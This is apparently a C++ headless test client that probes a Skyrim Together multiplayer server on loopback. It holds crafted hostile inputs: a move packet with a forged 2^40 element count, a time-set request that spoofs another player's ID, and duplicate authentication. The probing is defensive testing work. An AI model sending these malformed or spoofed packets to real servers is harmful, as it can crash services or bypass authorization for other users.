#include <chrono>
#include <cstdint>
#include <cstdio>
#include <iostream>
#include <optional>
#include <string>
#include <thread>

#include <EncodingPch.h>
#include <BuildInfo.h>
#include <Client.hpp>
#include <Packet.hpp>
#include <Messages/AuthenticationRequest.h>
#include <Messages/AuthenticationResponse.h>
#include <Messages/SetTimeCommandRequest.h>
#include <Messages/NotifySetTimeResult.h>
#include <Messages/ClientReferencesMoveRequest.h>
#include <Messages/SendChatMessageRequest.h>
#include <TiltedCore/Serialization.hpp>
#include <Messages/ServerMessageFactory.h>
#include <TiltedCore/Buffer.hpp>
#include <TiltedCore/ViewBuffer.hpp>
#include <TiltedCore/ScratchAllocator.hpp>

using namespace TiltedPhoques;

static const char* ResponseTypeToStr(AuthenticationResponse::ResponseType t)
{
    using RT = AuthenticationResponse::ResponseType;
    switch (t)
    {
    case RT::kAccepted: return "kAccepted";
    case RT::kWrongVersion: return "kWrongVersion";
    case RT::kModsMismatch: return "kModsMismatch";
    case RT::kClientModsDisallowed: return "kClientModsDisallowed";
    case RT::kWrongPassword: return "kWrongPassword";
    case RT::kServerFull: return "kServerFull";
    default: return "kUnknown";
    }
}

static const char* DisconnectReasonToStr(Client::EDisconnectReason r)
{
    switch (r)
    {
    case Client::kTimeout: return "kTimeout";
    case Client::kLocalProblem: return "kLocalProblem";
    case Client::kKicked: return "kKicked";
    case Client::kCannotResolve: return "kCannotResolve";
    case Client::kAborted: return "kAborted";
    case Client::kNormal: return "kNormal";
    default: return "kUnknown";
    }
}

// STAB-002 / A-14: a ClientReferencesMoveRequest whose element count claims 2^40 entries but carries none.
struct OversizedCountMove final : ClientMessage
{
    OversizedCountMove() : ClientMessage(ClientReferencesMoveRequest::Opcode) {}
    void SerializeRaw(Buffer::Writer& aWriter) const noexcept override
    {
        Serialization::WriteVarInt(aWriter, 1);              // Tick
        Serialization::WriteVarInt(aWriter, 1ull << 40);     // count (forged)
    }
    void DeserializeRaw(Buffer::Reader&) noexcept override {}
};

class HeadlessClient final : public Client
{
public:
    HeadlessClient(std::string mode, std::string password)
        : m_mode(std::move(mode))
        , m_password(std::move(password))
    {
    }

    bool SendMsg(const ClientMessage& acMessage)
    {
        static thread_local ScratchAllocator s_allocator(1 << 18);
        struct ScopedReset { ~ScopedReset() { s_allocator.Reset(); } } guard;

        if (!IsConnected())
            return false;

        ScopedAllocator _{s_allocator};
        Buffer buffer(1 << 16);
        Buffer::Writer writer(&buffer);
        writer.WriteBits(0, 8);
        acMessage.Serialize(writer);

        PacketView packet(reinterpret_cast<char*>(buffer.GetWriteData()), writer.Size());
        Client::Send(&packet, kReliable);
        return true;
    }

    AuthenticationRequest MakeAuthRequest(const std::string& version, const std::string& username)
    {
        AuthenticationRequest req{};
        req.Version = version.c_str();
        req.SKSEActive = false;
        req.MO2Active = false;
        req.Token = m_password.c_str();
        req.DiscordId = 0;
        req.Username = username.c_str();
        req.WorldSpaceId = GameId{0, 0x3C}; // Tamriel
        req.CellId = GameId{0, 0x9644};
        req.Level = 1;
        req.PlayerTime.TimeScale = 20.0f;
        req.PlayerTime.Time = 12.0f;
        req.PlayerTime.Day = 17;
        req.PlayerTime.Month = 7;
        req.PlayerTime.Year = 201;
        return req;
    }

    void OnConnected() override
    {
        m_connected = true;
        std::cout << "[client] OnConnected() fired (BUILD_COMMIT=" << BUILD_COMMIT << ")\n" << std::flush;

        if (m_mode == "wrong-version")
        {
            auto req = MakeAuthRequest("v0.0.0-incompatible", "HeadlessWrongVer");
            std::cout << "[client] Sending AuthenticationRequest (Version=" << req.Version.c_str() << ")\n" << std::flush;
            SendMsg(req);
        }
        else
        {
            auto req = MakeAuthRequest(BUILD_COMMIT, "HeadlessProbe");
            std::cout << "[client] Sending AuthenticationRequest #1 (Version=" << req.Version.c_str() << ")\n" << std::flush;
            SendMsg(req);
        }
    }

    void OnConsume(const void* apData, uint32_t aSize) override
    {
        ServerMessageFactory factory;
        ViewBuffer buf(static_cast<uint8_t*>(const_cast<void*>(apData)), aSize);
        Buffer::Reader reader(&buf);

        auto pMessage = factory.Extract(reader);
        if (!pMessage)
        {
            std::cout << "[client] OnConsume: failed to parse packet (" << aSize << " bytes)\n" << std::flush;
            return;
        }

        const auto opcode = pMessage->GetOpcode();
        std::cout << "[client] OnConsume: ServerOpcode=" << static_cast<int>(opcode) << " (" << aSize << " bytes)\n" << std::flush;

        if (opcode == kNotifySetTimeResult)
        {
            auto pRes = CastUnique<NotifySetTimeResult>(std::move(pMessage));
            m_setTimeResult = static_cast<int>(pRes->Result);
            std::cout << "[client] SetTimeResult=" << (pRes->Result == NotifySetTimeResult::SetTimeResult::kSuccess ? "kSuccess" : "kNoPermission") << "\n" << std::flush;
            return;
        }

        if (opcode == kAuthenticationResponse)
        {
            auto pResp = CastUnique<AuthenticationResponse>(std::move(pMessage));
            m_gotAuthResponse = true;
            m_authResponseTime = std::chrono::steady_clock::now();
            std::cout << "[client] AuthenticationResponse: Type=" << ResponseTypeToStr(pResp->Type)
                      << " Version=" << pResp->Version.c_str()
                      << " PlayerId=" << pResp->PlayerId
                      << " ModsCount=" << pResp->UserMods.ModList.size()
                      << " Difficulty=" << pResp->Settings.Difficulty
                      << "\n" << std::flush;

            if (m_mode == "chat-prespawn" && pResp->Type == AuthenticationResponse::ResponseType::kAccepted && !m_sentBig)
            {
                // STAB-002 / A-15: chat before any character exists (a real client spawns one later).
                m_sentBig = true;
                SendChatMessageRequest chat{};
                chat.MessageType = kGlobalChat;
                chat.ChatMessage = "hello before spawn";
                std::cout << "[client] Sending chat before spawn (A-15)\n" << std::flush;
                SendMsg(chat);
            }

            if (m_mode == "bigcount" && pResp->Type == AuthenticationResponse::ResponseType::kAccepted && !m_sentBig)
            {
                m_sentBig = true;
                std::cout << "[client] Sending oversized-count ClientReferencesMoveRequest (A-14)\n" << std::flush;
                SendMsg(OversizedCountMove{});
            }

            if (m_mode == "settime" && pResp->Type == AuthenticationResponse::ResponseType::kAccepted && !m_sentSetTime)
            {
                // STAB-002 / A-16: ask the server to set the time, claiming PlayerId m_claimId (default: our own).
                m_sentSetTime = true;
                SetTimeCommandRequest req{};
                req.Hours = 6;
                req.Minutes = 0;
                req.PlayerId = m_claimId >= 0 ? static_cast<uint32_t>(m_claimId) : pResp->PlayerId;
                std::cout << "[client] Sending SetTimeCommandRequest claiming PlayerId=" << req.PlayerId << "\n" << std::flush;
                SendMsg(req);
            }

            if (m_mode == "dup-auth" && pResp->Type == AuthenticationResponse::ResponseType::kAccepted && !m_sentDupAuth)
            {
                m_sentDupAuth = true;
                auto req2 = MakeAuthRequest(BUILD_COMMIT, "HeadlessProbeDup");
                std::cout << "[client] Sending DUPLICATE AuthenticationRequest #2 on same connection (A-13)\n" << std::flush;
                SendMsg(req2);
            }
        }
    }

    void OnDisconnected(EDisconnectReason aReason) override
    {
        m_disconnected = true;
        std::cout << "[client] OnDisconnected: Reason=" << DisconnectReasonToStr(aReason) << "\n" << std::flush;
    }

    void OnUpdate() override {}

    bool m_connected{false};
    bool m_disconnected{false};
    bool m_gotAuthResponse{false};
    bool m_sentDupAuth{false};
    bool m_sentSetTime{false};
    bool m_sentBig{false};
    int m_setTimeResult{-1};
    long long m_claimId{-1};
    std::chrono::steady_clock::time_point m_authResponseTime{};

private:
    std::string m_mode;
    std::string m_password;
};

int main(int argc, char** argv)
{
    std::string host = "127.0.0.1";
    int port = 10599;
    std::string password = "";
    std::string mode = "valid";
    int timeoutMs = 5000;
    long long claimId = -1;

    for (int i = 1; i < argc; ++i)
    {
        std::string arg = argv[i];
        if (arg == "--host" && i + 1 < argc) host = argv[++i];
        else if (arg == "--port" && i + 1 < argc) port = std::stoi(argv[++i]);
        else if (arg == "--password" && i + 1 < argc) password = argv[++i];
        else if (arg == "--mode" && i + 1 < argc) mode = argv[++i];
        else if (arg == "--claim-id" && i + 1 < argc) claimId = std::stoll(argv[++i]);
        else if (arg == "--timeout-ms" && i + 1 < argc) timeoutMs = std::stoi(argv[++i]);
    }

    // Safety guard: strictly loopback only
    if (host != "127.0.0.1")
    {
        std::cerr << "[client] REFUSED: only 127.0.0.1 loopback is permitted.\n";
        return 2;
    }

    const std::string endpoint = host + ":" + std::to_string(port);
    std::cout << "[client] Mode=" << mode << " Endpoint=" << endpoint << "\n" << std::flush;

    HeadlessClient client(mode, password);
    client.m_claimId = claimId;
    if (!client.ConnectByIp(endpoint))
    {
        std::cerr << "[client] ConnectByIp failed for " << endpoint << "\n";
        return 1;
    }

    const auto start = std::chrono::steady_clock::now();
    while (true)
    {
        client.Update();
        std::this_thread::sleep_for(std::chrono::milliseconds(15));

        const auto now = std::chrono::steady_clock::now();
        const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(now - start).count();

        if (client.m_disconnected)
            break;

        if (mode == "valid" && client.m_gotAuthResponse)
        {
            const auto sinceAuth = std::chrono::duration_cast<std::chrono::milliseconds>(now - client.m_authResponseTime).count();
            if (sinceAuth >= 600)
            {
                std::cout << "[client] Closing cleanly after receiving auth response.\n" << std::flush;
                client.Close();
                break;
            }
        }

        if ((mode == "bigcount" || mode == "chat-prespawn") && client.m_sentBig)
        {
            std::this_thread::sleep_for(std::chrono::milliseconds(1500));
            client.Close();
            break;
        }

        if (mode == "settime" && client.m_setTimeResult >= 0)
        {
            client.Close();
            break;
        }

        if (mode == "dup-auth" && client.m_sentDupAuth)
        {
            const auto sinceAuth = std::chrono::duration_cast<std::chrono::milliseconds>(now - client.m_authResponseTime).count();
            if (sinceAuth >= 2500)
            {
                std::cout << "[client] 2.5s elapsed after duplicate auth without disconnect; closing.\n" << std::flush;
                client.Close();
                break;
            }
        }

        if (elapsed >= timeoutMs)
        {
            std::cout << "[client] Timeout (" << timeoutMs << "ms) reached; closing.\n" << std::flush;
            client.Close();
            break;
        }
    }

    return client.m_gotAuthResponse ? 0 : 1;
}
